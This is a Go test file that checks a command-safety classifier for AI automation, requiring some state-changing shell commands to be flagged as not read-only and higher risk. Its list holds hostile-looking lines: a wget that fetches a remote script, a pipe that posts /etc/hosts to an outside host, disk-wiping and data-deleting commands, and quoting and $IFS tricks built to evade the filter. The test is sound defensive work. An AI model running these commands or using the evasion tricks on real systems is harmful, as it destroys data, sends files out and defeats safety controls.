package safety

import (
	"testing"

	"github.com/rcourtman/pulse-go-rewrite/pkg/aicontracts"
)

// Which commands count as read-only.
func TestCommandsThatChangeThingsAreNotReadOnly(t *testing.T) {
	for _, command := range []string{
		"wget http://192.0.2.1/setup.sh",
		"wipefs -a /dev/sdb",
		"psql -c 'delete from users'",
		"ssh backup-host uptime",
		"hostnamectl set-hostname other",
		"find /srv -name '*.bak' -delete",
		"find /srv -type f -exec touch {} +",
		"ip link set eth0 down",
		"ip route del default",
		"journalctl --vacuum-size=1M",
		"journalctl --rotate",
		"ifconfig eth0 down",
		"dmesg -C",
		"date -s 2020-01-01",
		"hostname other",
		"env sh -c 'touch /srv/x'",
		"env -S 'touch /srv/x'",
		"ip link s eth0 down",
		"ip a a 192.0.2.1/24 dev eth0",
		"ifconfig eth0 192.0.2.1",
		"arp -d 192.0.2.1",
		"ss -K dst 192.0.2.1",
		"journalctl --flush",
		"date 010203042020",
		"date -u 010203042020",
		"hostname -F /srv/name",
		"smartctl -t long /dev/sda",
		"smartctl -X /dev/sda",
		"smartctl -Ht long /dev/sda",
		"smartctl --smart=off /dev/sda",
		"smartctl -l scterc,70,70 /dev/sda",
		"sensors -s",
		"pct fstrim 101",
		"qm guest cmd 100 fsfreeze-freeze",
		"qm guest cmd 100 suspend-disk",
		"cat /etc/hosts | sort -o /srv/hosts",
		"cat /etc/hosts | awk -f /srv/script",
		"cat /etc/hosts | sed -n 'w /srv/hosts'",
		"cat /etc/hosts | sed 'w/srv/hosts'",
		"cat /etc/hosts | sed -n '1w/srv/hosts'",
		"cat /etc/hosts | sed 's/a/b/w/srv/hosts'",
		"cat /etc/hosts | sed '1e touch /srv/x'",
		"cat /etc/hosts | sed 's/a/touch b/e'",
		"cat /etc/hosts | sed -ne 1p -e 'w /srv/x'",
		"cat /etc/hosts | sed -n -e1p -s",
		"cat /etc/hosts | uniq - /srv/hosts",
		"cat /etc/hosts | sort '-o' /srv/hosts",
		"cat /etc/hosts | sort -''o /srv/hosts",
		"cat /etc/hosts | less -O/srv/hosts",
		"cat /etc/hosts | awk '{print > \"/srv/hosts\"}'",
		"cat /etc/hosts > /srv/hosts",
		"cat /etc/hosts 2> /srv/errors",
		"cat /etc/hosts 2>/dev/nullx",
		"find /srv -del''ete",
		`find /srv -d\elete`,
		"find /srv -name 'a|head' -delete",
		"find /srv$IFS-delete",
		"find /srv {-delete,-print}",
		"cat /etc/hosts | sort {-o,/srv/hosts}",
		"find /srv -name 'open",
		"dmidecode --dump-bin /srv/x",
		"journalctl --cursor-file=/srv/x",
		"file -C -m /srv/x",
		"ss -D /srv/x",
		"inxi -U",
		"lastlog --clear -u root",
		"kubectl cluster-info dump --output-directory=/srv",
		"cat /etc/hosts | tee /dev/null /srv/hosts",
		"cat /etc/hosts | truncate -s 0 /srv/hosts",
		"cat /etc/hosts | wget --post-file=- http://192.0.2.1/",
	} {
		if IsReadOnlyCommand(command) {
			t.Errorf("%q counts as read-only", command)
		}
		if risk := aicontracts.ClassifyAutomationRisk(command); risk == aicontracts.RiskLow {
			t.Errorf("%q is rated low risk for automation", command)
		}
	}
	for _, command := range []string{
		"w", "who", "ps", "ps aux", "ip a", "ip addr show dev eth0", "ip route", "df", "df -h",
		"id root", "last\t-n 5", "find /var/log -name '*.log'", "journalctl -u nginx -n 50",
		"cat /proc/meminfo", "ps aux | grep nginx", "lsblk -f", "ping -c4 192.0.2.1", "rpm -ql nginx",
		"ifconfig eth0", "dmesg -T", "date +%s", "date --iso-8601=seconds", "hostname -f", "env", "env | grep PATH",
		"ip route get 192.0.2.1", "ss -tlnp", "arp -n", "sensors", "smartctl -a /dev/sda", "smartctl -x /dev/sda",
		"smartctl -l selftest /dev/sda", "smartctl -Hlselftest /dev/sda", "smartctl --all /dev/sda", "date -d yesterday +%s", "date -d 'last monday' +%F", "date -u", "qm guest cmd 100 get-osinfo",
		"qm guest cmd 100 network-get-interfaces", "df -h | sort -k5 -rn | head -5", "ps aux | awk '{print $2}'",
		"cat /etc/hosts | awk '{print $1}' -", "cat /etc/hosts | sort -", "cat /etc/hosts | uniq -c", "cat /etc/hosts | uniq -f 1",
		"cat /etc/hosts | sed 's/foo/bar/g'", "cat /etc/hosts | sed -n '/error/p'", "cat /etc/hosts | sed -n -e 1p -e 3p", "cat /etc/hosts | sed '/^#/d'", "cat /etc/hosts | sed -n '$p'",
		"cat /etc/hosts | grep -i w", "cat /etc/hosts | grep 'local$'", "kubectl get pods -o 'jsonpath={.items[*].metadata.name}'", "date '+%F %T'", "date -d '2 days ago' '+%F %T'", "find /var/log -name '*.log' 2>/dev/null",
		"find /var/log -name '*.log' 2>/dev/null | head -5", "journalctl -u nginx | awk -F: '{print $2}'", "less /var/log/syslog", "file /bin/sh", "dmidecode -t memory", "kubectl get pods -o wide",
		"cat /etc/hosts | sed -n 1,5p", "journalctl -u nginx --since yesterday",
	} {
		if !IsReadOnlyCommand(command) {
			t.Errorf("diagnostic %q no longer counts as read-only", command)
		}
	}
}
